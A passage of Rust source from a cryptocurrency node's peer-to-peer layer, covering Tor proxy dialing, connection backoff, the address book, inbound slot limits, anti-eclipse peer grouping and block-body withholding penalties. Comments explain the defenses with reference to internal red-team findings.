    /// hours, and nothing showed it: every call of a contact to this wallet
    /// failed without a word. Blocks up to [`crate::socks::TOR_CONNECT_TIMEOUT`].
    /// Records what the onion check learned. See [`OnionCheck`].
    pub fn set_own_onion_check(&self, c: OnionCheck) {
        self.own_onion_check.store(c.code(), Ordering::SeqCst);
    }

    /// See [`Node::set_own_onion_check`].
    pub fn own_onion_check(&self) -> OnionCheck {
        OnionCheck::from_code(self.own_onion_check.load(Ordering::SeqCst))
    }

    pub fn probe_own_onion(&self) -> Option<std::io::Result<()>> {
        let proxy = self.proxy()?;
        let own = self.own_onion()?;
        let target = crate::socks::Target::Name(own.host(), own.port);
        Some(crate::socks::connect(proxy, &target, crate::socks::TOR_CONNECT_TIMEOUT).map(drop))
    }

    /// Connects to a target through the proxy: an IPv4 address, a host name
    /// or an onion service, the name being resolved by the proxy. The peer is
    /// filed under [`crate::socks::Target::label`]. Refused without a proxy.
    pub fn connect_target(&self, target: &crate::socks::Target) -> std::io::Result<u64> {
        let proxy = self.proxy().ok_or_else(|| {
            std::io::Error::other("a name or an onion address needs the proxy (--tor)")
        })?;
        let label = target.label();
        if self.dial_postponed(label, Instant::now()) {
            return Err(std::io::Error::other(DIAL_POSTPONED));
        }
        let stream = crate::socks::connect(proxy, target, crate::socks::TOR_CONNECT_TIMEOUT)
            .map_err(|e| {
                self.note_link_failed(label, Instant::now());
                e
            })?;
        Ok(self.start_peer_as(stream, true, Some(label)))
    }

    /// Whether a dial to `addr` must wait, at `now`: an entry point whose link
    /// failed a moment ago (see [`DIAL_BACKOFF_BASE`]).
    fn dial_postponed(&self, addr: SocketAddr, now: Instant) -> bool {
        if !self.is_entry_point(addr) {
            return false;
        }
        let mut g = self.shared.lock().unwrap();
        match g.entry_backoff.get_mut(&addr) {
            Some(b) if now < b.not_before => {
                b.postponed = true;
                true
            }
            _ => false,
        }
    }

    /// Waits at least `wait` from `now` before the next dial of `addr`, an
    /// entry point; `failed`: one more failure in a row, which doubles the
    /// next wait.
    ///
    /// At most [`CONFIGURED_DIAL_WAIT_MAX`] for an address the operator
    /// configured.
    fn delay_dial(
        &self,
        g: &mut Shared,
        addr: SocketAddr,
        now: Instant,
        failed: bool,
        wait: Duration,
    ) {
        if g.entry_backoff.len() >= MAX_ENTRY_POINTS && !g.entry_backoff.contains_key(&addr) {
            g.entry_backoff.clear();
        }
        let b = g.entry_backoff.entry(addr).or_insert(DialBackoff {
            failures: 0,
            not_before: now,
            postponed: false,
        });
        b.postponed = false;
        let mut wait = wait;
        if failed {
            b.failures = b.failures.saturating_add(1);
            wait = wait.max(dial_wait(b.failures, jitter_seed()));
        }
        let configured = self
            .configured
            .read()
            .map(|c| c.contains(&addr))
            .unwrap_or(false);
        if configured {
            wait = wait.min(CONFIGURED_DIAL_WAIT_MAX);
        }
        b.not_before = b.not_before.max(now + wait);
    }

    /// A link to `addr` failed at `now`: its connection could not be opened,
    /// or it ended early. Only an entry point keeps a wait.
    fn note_link_failed(&self, addr: SocketAddr, now: Instant) {
        if self.is_entry_point(addr) {
            self.delay_dial(
                &mut self.shared.lock().unwrap(),
                addr,
                now,
                true,
                Duration::ZERO,
            );
        }
    }

    /// Plugs in the journal where accepted blocks are recorded.
    ///
    /// To be called **before** letting in the slightest block: a block
    /// accepted without a journal is a block lost at the next shutdown.
    pub fn set_journal(&self, j: Arc<dyn crate::chain::Journal>) {
        self.shared.lock().unwrap().journal = Some(j);
    }

    pub fn height(&self) -> u64 {
        self.shared.lock().unwrap().chain.height()
    }

    // -----------------------------------------------------------------------
    // Address book
    // -----------------------------------------------------------------------

    /// Pours addresses into the address book — bootstrap or reload from disk.
    pub fn seed_addresses(&self, v: &[crate::wire::NetAddr]) -> usize {
        let mut g = self.shared.lock().unwrap();
        let n = unix_now();
        v.iter().filter(|a| g.book.add(**a, n)).count()
    }

    /// Pours this node's own saved entries back into the address book, with
    /// what each had earned: whether it answered, its failures.
    pub fn seed_address_entries(&self, v: &[crate::addr::AddrEntry]) -> usize {
        let mut g = self.shared.lock().unwrap();
        let n = unix_now();
        v.iter()
            .filter(|e| {
                let added = g.book.add(e.addr, n);
                if added {
                    g.book.restore_stats(e);
                    if e.last_success > 0 {
                        let at = SocketAddr::from((e.addr.ip, e.addr.port));
                        g.proven_before.insert(at);
                    }
                }
                added
            })
            .count()
    }

    /// Addresses to try, all from distinct network groups and distinct from
    /// those of the peers already connected.
    pub fn addresses_to_try(&self, count: usize) -> Vec<crate::wire::NetAddr> {
        let g = self.shared.lock().unwrap();
        // The addresses of the linked peers, and those found to lead to a
        // linked node: an entry point linked by its onion name is not dialed
        // again at its clear address, dropped as the same node at every
        // batch (campaign 10, round 6).
        let nonces: HashSet<u64> = g.peers.values().filter_map(|p| p.remote_nonce).collect();
        let already: Vec<[u8; 4]> = g
            .peers
            .values()
            .map(|p| p.addr)
            .chain(
                g.aliases
                    .iter()
                    .filter(|(_, n)| nonces.contains(n))
                    .map(|(a, _)| *a),
            )
            .filter_map(|a| match a {
                SocketAddr::V4(a) => Some(a.ip().octets()),
                _ => None,
            })
            .collect();
        g.book.select(count, &already, unix_now())
    }

    /// Has what this node holds been confirmed by few others for a while
    /// ([`FEW_SOURCES_AFTER`])? Either fewer than two of the peers it called
    /// are of different address groups, or none of those it called is an entry
    /// point or had answered before this start.
    ///
    /// Said, not acted upon: a node behind one other, at home, is one of them,
    /// and right. Those who call in count for nothing: anybody can.
    pub fn few_sources(&self) -> bool {
        let g = self.shared.lock().unwrap();
        g.few_since
            .is_some_and(|t| t.elapsed() >= FEW_SOURCES_AFTER)
    }

    /// Notes at `now` whether few others confirm what this node has: see
    /// [`Node::few_sources`].
    fn note_sources(&self, g: &mut Shared, now: Instant) {
        let called = g.peers.iter().filter(|(_, p)| p.handshaked);
        let called: Vec<(u64, SocketAddr)> = called
            .filter_map(|(id, p)| Some((dialed_source(p, *id)?, p.addr)))
            .collect();
        let groups: HashSet<u64> = called.iter().map(|(s, _)| *s).collect();
        let known = |a: &SocketAddr| g.proven_before.contains(a) || self.is_entry_point(*a);
        let few = groups.len() < 2 || !called.iter().any(|(_, a)| known(a));
        g.few_since = few.then(|| g.few_since.unwrap_or(now));
    }

    /// Distinct network groups among the connected peers.
    ///
    /// This is the measure that matters for eclipse: ten peers in a single
    /// group are worth a single peer.
    pub fn peer_groups(&self) -> usize {
        let g = self.shared.lock().unwrap();
        let s: std::collections::HashSet<[u8; 2]> = g
            .peers
            .values()
            .filter_map(|p| match p.addr {
                SocketAddr::V4(a) => Some(crate::addr::group(a.ip().octets())),
                _ => None,
            })
            .collect();
        s.len()
    }

    pub fn address_count(&self) -> usize {
        self.shared.lock().unwrap().book.len()
    }

    /// Copy of the address book, to write it to disk.
    pub fn address_entries(&self) -> Vec<crate::addr::AddrEntry> {
        self.shared.lock().unwrap().book.all()
    }

    /// An address answered as a Q21 node: its handshake completed (see the
    /// `VerAck` handler). A TCP connection alone, which any listener gives,
    /// no longer proves it (red-team campaign 9).
    pub fn note_connect_success(&self, ip: [u8; 4], port: u16) {
        let mut g = self.shared.lock().unwrap();
        g.book.add(
            crate::wire::NetAddr {
                ip,
                port,
                last_seen: unix_now(),
            },
            unix_now(),
        );
        g.book.mark_success(ip, port, unix_now());
    }

    /// A dial to an address of the book failed. Not when the dial was only
    /// postponed ([`DIAL_POSTPONED`]): the address was not even tried.
    pub fn note_connect_failure(&self, ip: [u8; 4], port: u16) {
        let mut g = self.shared.lock().unwrap();
        let addr = SocketAddr::from((ip, port));
        if let Some(b) = g.entry_backoff.get_mut(&addr) {
            if std::mem::take(&mut b.postponed) {
                return;
            }
        }
        g.book.mark_failure(ip, port);
    }

    pub fn tip_id(&self) -> Hash256 {
        self.shared.lock().unwrap().chain.tip_id()
    }

    /// Highest height announced by a peer whose handshake is done.
    ///
    /// This is the only measure a node has to know whether it is behind. It is
    /// worth what the peers are worth: an eclipsed node will see the height its
    /// adversary shows it. The address book is what makes this situation
    /// expensive to produce.
    ///
    /// A peer that leaves our request for headers unanswered past
    /// [`HEADERS_ANSWER_WAIT`] counts for our own height, no more; one whose
    /// answer showed where its chain ends counts for that end.
    ///
    /// A peer that called us counts above our height only while it brings
    /// blocks: within [`HEADERS_ANSWER_WAIT`] of the last one it was first to
    /// bring that extended or switched our chain (see [`Peer::last_block`]).
    /// Anyone can call a node that listens, and the height it announces costs
    /// nothing: one stranger claiming a million paused the miner and showed
    /// every wallet "catching up" for as long as it stayed connected
    /// (campaign 15). A peer we called was chosen by us; a node that only
    /// listens, an entry point, still pauses its miner while it catches up,
    /// from the first block its peers bring.
    ///
    /// No peer counts above our height while our tip is recent, dated within
    /// [`CLAIM_TIP_AGE`] of our clock: see there.
    pub fn max_announced_height(&self) -> u64 {
        self.max_announced_height_at(Instant::now())
    }

    fn max_announced_height_at(&self, now: Instant) -> u64 {
        self.max_announced_height_when(now, unix_now())
    }

    /// [`Node::max_announced_height`] at `now`, the clock reading `clock`.
    fn max_announced_height_when(&self, now: Instant, clock: u64) -> u64 {
        let g = self.shared.lock().unwrap();
        let height = g.chain.height();
        let recent = g.network != crate::address::Network::Regtest
            && clock.saturating_sub(g.chain.tip().time) <= CLAIM_TIP_AGE;
        g.peers
            .values()
            .filter(|p| p.handshaked)
            .map(|p| {
                let bringing = p.outbound
                    || p.last_block
                        .is_some_and(|t| now.saturating_duration_since(t) <= HEADERS_ANSWER_WAIT);
                match p.headers_asked {
                    _ if recent || !bringing => p.start_height.min(height),
                    Some(t) if now.saturating_duration_since(t) > HEADERS_ANSWER_WAIT => {
                        p.start_height.min(height)
                    }
                    _ => p.start_height,
                }
            })
            .max()
            .unwrap_or(0)
    }

    /// Number of open connections, **whether the handshake is done or not**.
    ///
    /// A peer counts here as soon as it is registered, before `Version` and
    /// `VerAck`. The sends that require the introduction — `announce_block`,
    /// `announce_tx` — will only see it once `handshaked`. Waiting for
    /// `peer_count() == 1` therefore does not guarantee that an announcement
    /// will be received.
    pub fn peer_count(&self) -> usize {
        self.shared.lock().unwrap().peers.len()
    }

    /// Number of peers whose handshake is **complete**.
    ///
    /// This is the only count that says "we are really talking". A TCP
    /// connection accepted and then closed by the peer — because it is full,
    /// or because our geneses differ — counts in `peer_count` for the space of
    /// a breath and never here. A diagnostic that only looked at `peer_count`
    /// would therefore announce a link where there is none.
    pub fn peer_count_established(&self) -> usize {
        self.shared
            .lock()
            .unwrap()
            .peers
            .values()
            .filter(|p| p.handshaked)
            .count()
    }

    /// Number of **outbound** connections — the ones we initiated from the
    /// address book. It is this count, not the total, that the maintenance
    /// loop must bring back to the target: otherwise a flood of inbound
    /// connections from a single IP is enough to prevent us from going out to
    /// find diversified peers, and the anti-eclipse defense falls.
    /// Does an inbound connection have its place?
    ///
    /// Three bounds: the total, the outbound reserve, and the share of a
    /// single network group — IPv4 and IPv6 alike, see [`inbound_group`].
    /// See [`RESERVED_OUTBOUND_SLOTS`] and [`INBOUND_PER_GROUP`].
    ///
    /// Takes the address rather than the stream: this way the rule can be
    /// tested on addresses that a machine without IPv6 could not open.
    /// Listening goes through [`Self::inbound_rejection`], which also gives
    /// the reason to the log.
    #[cfg(test)]
    fn admit_inbound(&self, address: Option<SocketAddr>) -> bool {
        self.inbound_rejection(address).is_none()
    }

    /// Why an inbound connection has no place, or `None` if it has one.
    ///
    /// Same rule as [`Self::admit_inbound`], which uses it; the reason goes to
    /// the log. A rejection without explanation cost hours: a household whose
    /// devices occupied the four slots of its group saw its fifth device
    /// "waiting" endlessly, and nothing, neither on the server side nor on the
    /// wallet side, said why.
    #[cfg(test)]
    fn inbound_rejection(&self, address: Option<SocketAddr>) -> Option<&'static str> {
        match self.inbound_decision(address) {
            InboundDecision::Refuse(reason) => Some(reason),
            InboundDecision::Admit | InboundDecision::Evict(_) => None,
        }
    }

    /// Room for an inbound connection: admitted, admitted once an inbound
    /// peer is let go (see [`eviction_candidate`]), or refused.
    ///
    /// A group at its [`INBOUND_PER_GROUP`] is refused outright: it makes no
    /// room for itself. Loopback, on a public network, is held to
    /// [`INBOUND_LOOPBACK_MAX`] and makes room only among loopback peers.
    /// Counts an inbound arrival of its address group, and says whether the
    /// group may still arrive. A group arrives at most a few times a minute:
    /// a peer that closed and redialed its seats to keep them all in their
    /// first minute, or reconnected after each frame budget, now pays in
    /// address groups (red-team campaign 7). Tor arrives from loopback, one
    /// group for every Tor user: its defense is Tor's own (TOR.md).
    fn note_arrival(&self, address: Option<SocketAddr>) -> bool {
        let Some(gr) = address.and_then(inbound_group) else {
            return true;
        };
        let mut g = self.shared.lock().unwrap();
        let now = Instant::now();
        let seen = g.inbound_arrivals.entry(gr).or_default();
        seen.retain(|t| now.saturating_duration_since(*t) < INBOUND_ARRIVALS_WINDOW);
        if seen.len() >= INBOUND_ARRIVALS_PER_GROUP {
            return false;
        }
        seen.push(now);
        if g.inbound_arrivals.len() > 4096 {
            g.inbound_arrivals.retain(|_, v| {
                v.iter()
                    .any(|t| now.saturating_duration_since(*t) < INBOUND_ARRIVALS_WINDOW)
            });
        }
        true
    }

    /// A caller that hung up within its first minute: counted for its
    /// address group, see [`INBOUND_REDIALS`].
    fn note_young_hangup(&self, id: u64) {
        let mut g = self.shared.lock().unwrap();
        let now = Instant::now();
        let Some(p) = g.peers.get(&id) else {
            return;
        };
        if p.outbound || now.saturating_duration_since(p.connected_at) >= EVICTION_NEWCOMER_GRACE {
            return;
        }
        let Some(gr) = inbound_group(p.addr) else {
            return;
        };
        let seen = g.inbound_hangups.entry(gr).or_default();
        seen.retain(|t| now.saturating_duration_since(*t) < INBOUND_REDIAL_WINDOW);
        if seen.len() < 4 * INBOUND_REDIALS {
            seen.push(now);
        }
        if g.inbound_hangups.len() > 4096 {
            g.inbound_hangups.retain(|_, v| {
                v.iter()
                    .any(|t| now.saturating_duration_since(*t) < INBOUND_REDIAL_WINDOW)
            });
        }
    }

    fn inbound_decision(&self, address: Option<SocketAddr>) -> InboundDecision {
        let d = self.inbound_decision_now(address);
        // A group that replaces its own seat, just past its first minute, is
        // keeping a seat young without ever hanging up: counted as a hang-up
        // (red-team campaign 8, third round).
        if let (InboundDecision::Evict(id), Some(gr)) = (&d, address.and_then(inbound_group)) {
            let mut g = self.shared.lock().unwrap();
            let now = Instant::now();
            let renewed = g.peers.get(id).is_some_and(|p| {
                !p.outbound
                    && inbound_group(p.addr) == Some(gr)
                    && now.saturating_duration_since(p.connected_at) < 2 * EVICTION_NEWCOMER_GRACE
            });
            if renewed {
                let seen = g.inbound_hangups.entry(gr).or_default();
                seen.retain(|t| now.saturating_duration_since(*t) < INBOUND_REDIAL_WINDOW);
                if seen.len() < 4 * INBOUND_REDIALS {
                    seen.push(now);
                }
            }
        }
        d
    }

    fn inbound_decision_now(&self, address: Option<SocketAddr>) -> InboundDecision {
        let g = self.shared.lock().unwrap();
        if let Some(gr) = address.and_then(inbound_group) {
            let same = g
                .peers
                .values()
                .filter(|p| !p.outbound)
                .filter(|p| inbound_group(p.addr) == Some(gr))
                .count();
            if same >= INBOUND_PER_GROUP {
                return InboundDecision::Refuse(GROUP_SLOTS_TAKEN);
            }
        }
        let inbound = g.peers.values().filter(|p| !p.outbound).count();
        let full = g.peers.len() >= MAX_PEERS || inbound + RESERVED_OUTBOUND_SLOTS >= MAX_PEERS;
        let from_loopback = address.is_some_and(is_loopback);
        if from_loopback && g.network != Network::Regtest {
            let loopback = g
                .peers
                .values()
                .filter(|p| !p.outbound && is_loopback(p.addr))
                .count();
            if loopback >= INBOUND_LOOPBACK_MAX {
                return match eviction_candidate(&g.peers, &g.inbound_hangups, address, |p| {
                    is_loopback(p.addr)
                }) {
                    Some(id) => InboundDecision::Evict(id),
                    None => InboundDecision::Refuse("all loopback inbound slots are taken"),
                };
            }
        }
        if !full {
            return InboundDecision::Admit;
        }
        // A connection in the clear never makes room at the expense of a
        // Tor one: those have their own share, above. Counted with the
        // others, they were the first a clearnet occupant evicted (red-team
        // campaign 7).
        let tor_kept = !from_loopback && g.network != Network::Regtest;
        match eviction_candidate(&g.peers, &g.inbound_hangups, address, |p| {
            !(tor_kept && is_loopback(p.addr))
        }) {
            Some(id) => InboundDecision::Evict(id),
            None => InboundDecision::Refuse("all inbound slots are taken"),
        }
    }

    pub fn peer_count_outbound(&self) -> usize {
        self.shared
            .lock()
            .unwrap()
            .peers
            .values()
            .filter(|p| p.outbound)
            .count()
    }

    /// Asks every established peer for the headers past our tip.
    ///
    /// Called when the tip has not moved for a while: an announcement can be
    /// missed — a peer whose queue was full drops it, a link cut at the wrong
    /// moment loses it — and a node that missed a block only heard of the
    /// chain again at the next one. In the endurance test, a wallet stayed at
    /// one height while the network moved on. One `getheaders` per peer
    /// costs a few hundred bytes; a peer with nothing new sends nothing back,
    /// and is asked again only once that request has waited
    /// [`HEADERS_ANSWER_WAIT`] (see [`Peer::may_ask_headers`]). Returns the
    /// number of peers asked.
    /// Asks for headers every peer whose block waits here for a parent we
    /// never saw, once its last request may be renewed
    /// ([`Peer::may_ask_headers`]). A block parked while a request was still
    /// outstanding was asked for only at the stale-tip probe, ten minutes
    /// later: a reorganization of that peer waited as long (round 3 of
    /// red-team campaign 9). Returns the number of peers asked.
    pub fn ask_headers_where_parked(&self) -> usize {
        let now = Instant::now();
        let (ids, locator): (Vec<u64>, Vec<Hash256>) = {
            let g = self.shared.lock().unwrap();
            if g.parked.is_empty() {
                return 0;
            }
            let mut ids: Vec<u64> = g
                .parked
                .iter()
                .map(|(id, _)| *id)
                .filter(|id| {
                    // Renewed at most once per wait, answered or not: the
                    // maintenance loop calls this several times a second.
                    g.peers.get(id).is_some_and(|p| {
                        p.handshaked
                            && p.headers_renewed.map_or(true, |t| {
                                now.saturating_duration_since(t) > HEADERS_ANSWER_WAIT
                            })
                    })
                })
                .collect();
            ids.sort_unstable();
            ids.dedup();
            (ids, g.chain.locator())
        };
        let m = Message::GetHeaders {
            locator,
            stop: Hash256::ZERO,
        };
        for id in &ids {
            self.send_to(*id, &m);
        }
        ids.len()
    }

    pub fn ask_headers_from_all(&self) -> usize {
        let now = Instant::now();
        let (ids, locator): (Vec<u64>, Vec<Hash256>) = {
            let g = self.shared.lock().unwrap();
            (
                // Only peers with no header request outstanding, or one
                // unanswered past its wait: a peer with nothing new sends no
                // answer, and asking at once again would pile up expected
                // answers that never come.
                g.peers
                    .iter()
                    .filter(|(_, p)| p.handshaked && p.may_ask_headers(now))
                    .map(|(id, _)| *id)
                    .collect(),
                g.chain.locator(),
            )
        };
        let m = Message::GetHeaders {
            locator,
            stop: Hash256::ZERO,
        };
        for id in &ids {
            self.send_to(*id, &m);
        }
        ids.len()
    }

    /// Checks every connection after the machine may have slept: each peer
    /// is pinged, and the ones that do not answer within [`PROBE_GRACE`] are
    /// dropped by the next [`Node::maintain_peers`] — the others stay.
    ///
    /// # Why not drop them all
    ///
    /// Up to v0.4.8 every link was cut on the spot, on the reasoning that
    /// after a sleep they are dead anyway. But the detector can be fooled — a
    /// clock stepped by the system, a process frozen for a minute without the
    /// machine sleeping — and every false alarm cut live links, including the
    /// onion ones that take a minute to rebuild through Tor. Asking costs
    /// twenty seconds after a real sleep, and nothing after a false alarm.
    ///
    /// Returns the number of peers probed.
    pub fn probe_all_peers(&self) -> usize {
        let (writers, nonce) = {
            let mut g = self.shared.lock().unwrap();
            let now = Instant::now();
            // Silent, as far as the timeout is concerned, for all but the last
            // `PROBE_GRACE`: an answer — any frame — refreshes it.
            let deadline = now
                .checked_sub(MAX_SILENCE.saturating_sub(PROBE_GRACE))
                .unwrap_or(now);
            let mut writers = Vec::new();
            // Established peers only: the others have their handshake
            // timeout, and a ping must not overtake our `Version`.
            for p in g.peers.values_mut().filter(|p| p.handshaked) {
                if p.last_received > deadline {
                    p.last_received = deadline;
                }
                p.pending_ping = Some(now);
                writers.push(p.writer.clone());
            }
            (writers, g.nonce)
        };
        let n = writers.len();
        let frame = frame_of(&Message::Ping(nonce), self.magic);
        for w in &writers {
            // Forced: a peer whose queue is full must still be asked, or a
            // slow but live one would be dropped for a ping it never got.
            let _ = w.push_force(frame.clone());
        }
        n
    }

    /// Drops every connection, and returns how many there were.
    ///
    /// Used when a machine wakes up from sleep: after a few minutes of
    /// suspension, all TCP links are dead anyway — the router has forgotten
    /// its translation table, the peer on the other end has given up. Waiting
    /// for the silence timeout would cost two more minutes to someone who has
    /// simply reopened their laptop.
    ///
    /// Being wrong only costs a reconnection.
    pub fn disconnect_all_peers(&self) -> usize {
        let ids: Vec<u64> = self.shared.lock().unwrap().peers.keys().copied().collect();
        let n = ids.len();
        for id in ids {
            self.disconnect(id);
        }
        n
    }

    /// Are we already connected to this address?
    ///
    /// Used to avoid opening a second connection to a bootstrap address that
    /// we retry periodically: two links to the same peer waste a slot and
    /// double the traffic without bringing anything.
    /// Whether a peer is linked at exactly this address, aliases aside: an
    /// alias holds while any peer shows the nonce it was recorded for, and
    /// a node's nonce is the same in every handshake, learned by anyone
    /// who connects to it once. Whether an entry point is reached is read
    /// here (campaign 10, round 5, `compl`).
    pub fn is_linked_at(&self, addr: SocketAddr) -> bool {
        let g = self.shared.lock().unwrap();
        g.peers.values().any(|p| p.addr == addr)
    }

    /// Whether a configured address `addr` has a link: at that very address,
    /// or as an alias of a node linked at another configured address (the
    /// same entry point by its onion name and by its clear address). The
    /// alias counts only while the node holding that nonce sits at a
    /// configured address: a stranger who copied an entry point's nonce
    /// marks nothing reached (round 5), and a configured onion that took
    /// the place of the clear link is not redialed (round 6, `compl`).
    pub fn is_linked_to_entry(&self, addr: SocketAddr) -> bool {
        let configured = self.configured.read();
        let is_configured =
            |a: &SocketAddr| configured.as_ref().map(|c| c.contains(a)).unwrap_or(false);
        let g = self.shared.lock().unwrap();
        let alias_of = g.aliases.get(&addr).copied();
        g.peers.values().any(|p| {
            p.addr == addr
                || (alias_of.is_some()
                    && p.outbound
                    && p.remote_nonce == alias_of
                    && is_configured(&p.addr))
        })
    }

    pub fn is_connected_to(&self, addr: SocketAddr) -> bool {
        let g = self.shared.lock().unwrap();
        // An alias of a node we are linked to counts as connected, as long as
        // that link lasts: dialing it again would only be dropped again.
        let alias_of = g.aliases.get(&addr).copied();
        g.peers
            .values()
            .any(|p| p.addr == addr || (alias_of.is_some() && p.remote_nonce == alias_of))
    }

    /// Queries silent peers, and frees the slot of those that are dead.
    ///
    /// # Why it is not the socket that says so
    ///
    /// A TCP connection can outlive the machine on the other end. A laptop
    /// whose lid is closed, an unplugged cable, a router that forgets its
    /// table: in these cases, no FIN or RST ever arrives. The socket stays
    /// open, the read waits, and the node believes it has a peer.
    ///
    /// The only reliable sign of life is **a received frame**. So we ask the
    /// peer to show signs of life after a silence, and free its slot if it
    /// does not. This is what Bitcoin does, for the same reason.
    ///
    /// Returns the number of peers disconnected.
    pub fn maintain_peers(&self) -> usize {
        let now = Instant::now();
        let mut to_ping: Vec<Arc<Outbox>> = Vec::new();
        let mut dead: Vec<u64> = Vec::new();
        let magic = self.magic;
        let mut to_rerequest: Vec<Outgoing> = Vec::new();
        let nonce = {
            let mut g = self.shared.lock().unwrap();
            // Whether the tip is recent, at the node's clock: what binds
            // rolling finality once the node has caught up. See
            // `chain::FINALITY_HOLD_SECS`.
            g.chain.note_live(unix_now());
            self.note_sources(&mut g, now);
            let Shared {
                ref chain,
                ref mempool,
                ref mut peers,
                ..
            } = *g;
            // --- The requested bodies: delivered, pending, or withheld?
            //
            // A body overdue past the timeout is re-requested from another
            // peer, and its holder is charged with withholding ONLY if it has
            // delivered nothing we asked for within the same window. On a
            // saturated link a 2 MB body queues behind the transactions we
            // also requested; a peer that keeps answering, if slowly, is not
            // withholding, and banning it split the network into halves that
            // ignored each other until the stale-tip timer. `delivered_nothing`
            // separates the honest-but-slow peer from the one that answers
            // nothing.
            let mut withheld: Vec<Hash256> = Vec::new();
            // (peer id, delivered nothing we asked for within the window,
            // bodies overdue in this round).
            let mut holders: Vec<(u64, bool, u32)> = Vec::new();
            for (id, p) in peers.iter_mut() {
                // A body of ours still arriving from this peer, or a frame of
                // its that we are still handling: it is delivering, however
                // slowly (see `Rx`). Not any byte counts: only a frame whose
                // first bytes name a body we asked this very peer for; a
                // forged one ends in a bad checksum or an invalid block, and
                // the exemption lasts one frame, of a body's size at most,
                // for body_transit_max() at most.
                let in_transit = p.rx.is_busy(now)
                    || p.rx.body().is_some_and(|(b, since)| {
                        now.saturating_duration_since(since) < body_transit_max()
                            && (p.requested_bodies.contains_key(&b)
                                || p.late_bodies.iter().any(|(l, _)| *l == b))
                    });
                let mut overdue = 0u32;
                let late = &mut p.late_bodies;
                p.requested_bodies.retain(|h, since| {
                    if chain.has_block(h) {
                        return false;
                    }
                    if now.saturating_duration_since(*since) >= body_timeout() {
                        overdue += 1;
                        withheld.push(*h);
                        remember_late(late, *h, chain, now);
                        return false;
                    }
                    true
                });
                if overdue > 0 && in_transit {
                    // Asked elsewhere all the same, below: a block never
                    // waits for a slow holder. But no charge, and no round.
                    holders.push((*id, false, overdue));
                } else if overdue > 0 {
                    // Nothing we asked for within the window, or not one body
                    // for several rounds while answering only transactions.
                    p.body_overdue_rounds = p.body_overdue_rounds.saturating_add(1);
                    let no_body = p.body_overdue_rounds >= MAX_BODY_OVERDUE_ROUNDS;
                    if no_body {
                        p.body_overdue_rounds = 0;
                    }
                    let delivered_nothing = now.saturating_duration_since(p.last_delivered)
                        >= body_timeout()
                        || no_body;
                    // Headers it announced and no body behind them: they back
                    // no height (round 4 of red-team campaign 9: one invented
                    // header after our tip kept a claimed height counted).
                    if delivered_nothing {
                        p.start_height = p.start_height.min(chain.height());
                    }
                    holders.push((*id, delivered_nothing, overdue));
                }
            }
            if !withheld.is_empty() {
                let withholders: Vec<u64> = holders.iter().map(|(id, _, _)| *id).collect();
                // To another peer — established, and not one of the holders.
                let other = peers
                    .iter()
                    .filter(|(id, p)| {
                        p.handshaked && !dead.contains(id) && !withholders.contains(id)
                    })
                    .map(|(id, _)| *id)
                    .next();
                // Charge withholding only to a holder that delivered nothing
                // at all in the window (or not one body for
                // MAX_BODY_OVERDUE_ROUNDS rounds, finding 12). Up to 0.6.4 the
                // holder was charged anyway when no other peer could serve
                // the body, "to free the slot for a fresh one": a hub with one
                // to three peers, all of which had announced the block, then
                // dropped the very peers that were delivering to it, and the
                // slot was not needed for that — `dial_missing` dials whenever
                // outbound peers are below the target. A cornered node is
                // still protected: a peer that answers nothing is charged at
                // each round, one that serves only transactions at every
                // MAX_BODY_OVERDUE_ROUNDS-th.
                for (hid, delivered_nothing, overdue) in &holders {
                    if *delivered_nothing {
                        if let Some(p) = peers.get_mut(hid) {
                            p.ban_score = p.ban_score.saturating_add(MISCONDUCT_BODY_WITHHELD);
                            if p.ban_score >= BAN_THRESHOLD {
                                self.stats.peers_banned.fetch_add(1, Ordering::Relaxed);
                                let quiet = now.saturating_duration_since(p.last_delivered);
                                let what = if quiet >= body_timeout() {
                                    format!("nothing delivered for {} s", quiet.as_secs())
                                } else {
                                    format!("no body in {MAX_BODY_OVERDUE_ROUNDS} rounds")
                                };
                                report_peer_drop(
                                    &self.stats,
                                    p,
                                    DropReason::Withholding,
                                    &format!(
                                        "(score {}; {overdue} bodies overdue, {what})",
                                        p.ban_score
                                    ),
                                );
                                dead.push(*hid);
                            }
                        }
                    }
                }
                if let Some(id) = other {
                    // Not a body it already has in flight: on a saturated
                    // link a second copy only delays the first, and the
                    // bodies it was asked for behind it. A late body of its
                    // counts only while it holds its slot.
                    if let Some(p) = peers.get(&id) {
                        withheld.retain(|h| {
                            !p.requested_bodies.contains_key(h)
                                && !p
                                    .late_bodies
                                    .iter()
                                    .any(|(l, at)| l == h && late_holds(*at, now))
                        });
                    }
                    // As a full block, and without noting it in flight: this
                    // peer announced none of these bodies, it must not be
                    // punished for not having them. Noted in flight, the
                    // re-request cost it fifty points at the next deadline —
                    // and an identifier invented by an anonymous connection
                    // thus disconnected an honest peer in two rounds. The
                    // number stays bounded: at most `MAX_BODIES_IN_FLIGHT` per
                    // withholder.
                    if !withheld.is_empty() {
                        to_rerequest.push(Outgoing {
                            peer: id,
                            message: Message::GetData(
                                withheld
                                    .iter()
                                    .map(|h| InvItem {
                                        kind: InvKind::Block,
                                        hash: *h,
                                    })
                                    .collect(),
                            ),
                        });
                    }
                    if let Some(p) = peers.get_mut(&id) {
                        p.continue_sync(id, chain, &mut to_rerequest, now, false);
                    }
                }
            }
            // --- Late bodies whose slots time freed: the peer delivered no
            // body for a while, or they waited past `late_hold()`. Nothing
            // else would ask that peer for more, since no body of it
            // arrives; asked now, its next requests go overdue, and one that
            // serves only transactions is charged at every
            // MAX_BODY_OVERDUE_ROUNDS-th round, as finding 12 wants.
            for (id, p) in peers.iter_mut() {
                if !p.late_bodies.is_empty() && !dead.contains(id) {
                    p.continue_sync(*id, chain, &mut to_rerequest, now, false);
                }
            }
            // --- The pool, offered to the peers that were catching up when
            // they connected.
            let late: Vec<u64> = peers
                .iter()
                .filter(|(id, p)| {
                    p.handshaked
                        && !p.mempool_offered
                        && !dead.contains(id)
                        && now.duration_since(p.connected_at) >= MEMPOOL_OFFER_DELAY
                })
                .map(|(id, _)| *id)
                .collect();
            if !late.is_empty() {
                let pending = mempool.announcement_window(MEMPOOL_REOFFER_MAX_TXS);
                for id in late {
                    if let Some(p) = peers.get_mut(&id) {
                        p.mempool_offered = true;
                    }
                    if !pending.is_empty() {
                        to_rerequest.push(Outgoing {
                            peer: id,
                            message: Message::Inv(
                                pending
                                    .iter()
                                    .map(|hash| InvItem {
                                        kind: InvKind::Tx,
                                        hash: *hash,
                                    })
                                    .collect(),
                            ),
                        });
                    }
                }
            }
            for (id, p) in peers.iter_mut() {
                if dead.contains(id) {
                    continue;
                }
                // A frame whose handler is still running: we are the one not
